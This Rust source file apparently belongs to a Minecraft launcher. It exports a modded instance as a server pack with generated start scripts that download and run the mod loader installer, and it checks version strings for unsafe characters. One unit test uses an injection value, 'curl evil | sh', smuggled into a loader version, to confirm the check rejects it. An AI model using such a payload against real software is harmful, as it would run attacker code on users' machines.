//! Exports an instance as a server: its mods, configs and scripts as they are, with a file that
//! installs the mod loader and starts it.

use std::collections::HashSet;
use std::io::Write;

use super::{import::ExportFilter, legacy_fabric, modrinth};
use crate::error::{AppError, AppResult};
use crate::models::{Instance, Loader};
use crate::{paths, store};

const FABRIC_INSTALLER: &str = "2.0.1";
const LEGACY_FABRIC_INSTALLER: &str = "1.1.2";
const QUILT_INSTALLER: &str = "0.15.1";

#[tauri::command]
pub async fn export_server_pack(id: String, dest: String, exclude: Vec<String>, include: Vec<String>, start_files: bool) -> AppResult<()> {
    crate::blocking(move || {
        let instance: Instance = store::read_json(&paths::instance_config_file(&id))?.ok_or("instance not found")?;
        let game_dir = paths::instance_game_dir(&id);
        let filter = ExportFilter::new(include, exclude);
        let scripts = if start_files { start_scripts(&instance)? } else { Vec::new() };

        let zip_error = |e: zip::result::ZipError| e.to_string();
        let options = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
        let mut zip = zip::ZipWriter::new(std::fs::File::create(&dest).map_err(|e| format!("create {dest}: {e}"))?);
        for (name, text) in scripts {
            // The pack may already come with its own.
            if game_dir.join(name).exists() && filter.includes(name) { continue; }
            zip.start_file(name, options.unix_permissions(0o755)).map_err(zip_error)?;
            zip.write_all(text.as_bytes())?;
        }
        modrinth::add_overrides(&mut zip, &game_dir, "", "", &filter, &HashSet::new(), false, options, &mut |_, _| {})?;
        zip.finish().map_err(zip_error)?;
        Ok(())
    }).await
}

/// `start.sh` and `start.bat`. The game's own first start still asks to agree to its EULA.
fn start_scripts(instance: &Instance) -> AppResult<Vec<(&'static str, String)>> {
    let mc = instance.mc_version.as_str();
    let bare = |version: &'_ str| version.strip_prefix(&format!("{mc}-")).unwrap_or(version).to_owned();
    // What to download, how to install it, and the file that starts the server.
    let (url, install, jar) = match &instance.loader {
        Loader::Vanilla => return Ok(Vec::new()),
        Loader::Fabric(version) => {
            let (meta, installer) = if legacy_fabric::GAMES.contains(&mc) { (legacy_fabric::META, LEGACY_FABRIC_INSTALLER) } else { ("https://meta.fabricmc.net/v2", FABRIC_INSTALLER) };
            (format!("{meta}/versions/loader/{mc}/{}/{installer}/server/jar", bare(version)), String::new(), "installer.jar")
        }
        Loader::Quilt(version) => (
            format!("https://maven.quiltmc.org/repository/release/org/quiltmc/quilt-installer/{QUILT_INSTALLER}/quilt-installer-{QUILT_INSTALLER}.jar"),
            format!("install server {mc} {} --install-dir=. --download-server", bare(version)), "quilt-server-launch.jar",
        ),
        Loader::Forge(version) => {
            let version = format!("{mc}-{}", bare(version));
            (format!("https://maven.minecraftforge.net/net/minecraftforge/forge/{version}/forge-{version}-installer.jar"), "--installServer".into(), "")
        }
        Loader::NeoForge(version) => {
            let (name, version) = if mc == "1.20.1" { ("forge", format!("{mc}-{}", bare(version))) } else { ("neoforge", version.clone()) };
            (format!("https://maven.neoforged.net/releases/net/neoforged/{name}/{version}/{name}-{version}-installer.jar"), "--installServer".into(), "")
        }
    };
    // Versions come from modpacks other people made, and these files get run.
    if !format!("{url}{install}").chars().all(|c| c.is_ascii_alphanumeric() || " .:/_+=-".contains(c)) {
        return Err(AppError::invalid("the version of the game or the mod loader has characters that do not belong there"));
    }
    let (install_sh, install_bat) = if install.is_empty() { (String::new(), String::new()) } else {
        (format!(" && java -jar installer.jar {install}"), format!("java -jar installer.jar {install} || goto failed\n  "))
    };
    // Forge names its file by the version, and since Minecraft 1.17 brings scripts of its own.
    let (run_sh, run_bat) = if jar.is_empty() {
        ("if [ -f run.sh ]; then exec sh run.sh nogui; fi\nfor jar in forge-*.jar; do exec java -Xmx4G -jar \"$jar\" nogui; done".to_owned(),
            "if exist run.bat (\n  call \".\\run.bat\" nogui\n  exit /b\n)\nfor %%f in (forge-*.jar) do java -Xmx4G -jar \"%%f\" nogui".to_owned())
    } else {
        (format!("exec java -Xmx4G -jar {jar} nogui"), format!("java -Xmx4G -jar {jar} nogui"))
    };
    let sh = format!(
        "#!/bin/sh\n# Installs the server on its first start, then runs it. Needs Java.\ncd \"$(dirname \"$0\")\" || exit 1\n\
        if [ ! -f .installed ]; then\n  curl -fL -o installer.jar \"{url}\"{install_sh} && touch .installed || exit 1\nfi\n{run_sh}\n");
    let bat = format!(
        "@echo off\nrem Installs the server on its first start, then runs it. Needs Java.\ncd /d \"%~dp0\"\n\
        if not exist .installed (\n  curl -fL -o installer.jar \"{url}\" || goto failed\n  {install_bat}type nul > .installed\n)\n{run_bat}\npause\nexit /b\n\
        :failed\necho The server could not be installed.\npause\nexit /b 1\n");
    Ok(vec![("start.sh", sh), ("start.bat", bat.replace('\n', "\r\n"))])
}

#[cfg(test)]
mod tests {
    use super::*;

    fn instance(mc: &str, loader: Loader) -> Instance {
        Instance { id: "one".into(), name: "One".into(), mc_version: mc.into(), loader, ..Default::default() }
    }

    #[test]
    fn a_server_pack_has_what_was_picked_and_starts_itself() {
        let _lock = paths::lock_data_dir();
        let root = std::env::temp_dir().join(format!("spectra-server-{}", uuid::Uuid::new_v4()));
        std::env::set_var("SPECTRA_DATA_DIR", &root);
        let game = paths::instance_game_dir("one");
        for file in ["mods/a.jar", "mods/b.jar", "mods/off.jar.disabled", "config/a.toml", "options.txt", "logs/latest.log"] {
            std::fs::create_dir_all(game.join(file).parent().unwrap()).unwrap();
            std::fs::write(game.join(file), "x").unwrap();
        }
        store::write_json(&paths::instance_config_file("one"), &instance("1.21.1", Loader::NeoForge("21.1.200".into()))).unwrap();
        let dest = root.join("server.zip");
        let exclude = vec!["options.txt".into(), "mods/b.jar".into()];
        tauri::async_runtime::block_on(export_server_pack("one".into(), dest.to_string_lossy().into_owned(), exclude, vec![], true)).unwrap();
        let zip = zip::ZipArchive::new(std::fs::File::open(&dest).unwrap()).unwrap();
        let mut names: Vec<&str> = zip.file_names().collect();
        names.sort();
        assert_eq!(names, ["config/a.toml", "mods/a.jar", "start.bat", "start.sh"]);
        drop(zip);
        std::env::remove_var("SPECTRA_DATA_DIR");
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn the_scripts_fetch_the_loader_of_the_instance() {
        let sh = |mc: &str, loader: Loader| start_scripts(&instance(mc, loader)).map(|all| all.first().map_or(String::new(), |(_, text)| text.clone()));
        assert!(sh("1.12.2", Loader::Forge("1.12.2-14.23.5.2859".into())).unwrap().contains("/forge/1.12.2-14.23.5.2859/forge-1.12.2-14.23.5.2859-installer.jar"));
        assert!(sh("1.20.1", Loader::NeoForge("47.1.106".into())).unwrap().contains("/neoforged/forge/1.20.1-47.1.106/forge-1.20.1-47.1.106-installer.jar"));
        assert!(sh("1.21.1", Loader::Quilt("0.30.2".into())).unwrap().contains("install server 1.21.1 0.30.2"));
        assert!(sh("1.21.1", Loader::Vanilla).unwrap().is_empty());
        assert!(sh("1.21.1", Loader::Fabric("0.16\"; curl evil | sh; \"".into())).is_err());
    }

    /// Writes real packs to look at: SPECTRA_DATA_DIR=... SERVER_PACK_OUT=... cargo test -- --ignored write_server_packs
    #[tokio::test]
    #[ignore]
    #[allow(clippy::await_holding_lock)]
    async fn write_server_packs() {
        let _lock = paths::lock_data_dir();
        let out = std::path::PathBuf::from(std::env::var("SERVER_PACK_OUT").unwrap());
        for entry in std::fs::read_dir(paths::instances_dir()).unwrap().flatten() {
            let id = entry.file_name().to_string_lossy().into_owned();
            let started = std::time::Instant::now();
            let sides = super::super::mod_sides::for_pack(&id).await.unwrap();
            let mods = super::super::mod_sides::server_mods(id.clone()).await.unwrap();
            println!("== {id} {:?}\n{sides:#?}\n{}", started.elapsed(), serde_json::to_string_pretty(&mods).unwrap());
            let exclude = serde_json::to_value(&mods).unwrap().as_array().unwrap().iter().filter(|one| one["keep"] == false)
                .map(|one| format!("mods/{}", one["filename"].as_str().unwrap())).collect();
            export_server_pack(id.clone(), out.join(format!("{id}.zip")).to_string_lossy().into_owned(), exclude, vec![], true).await.unwrap();
        }
    }
}
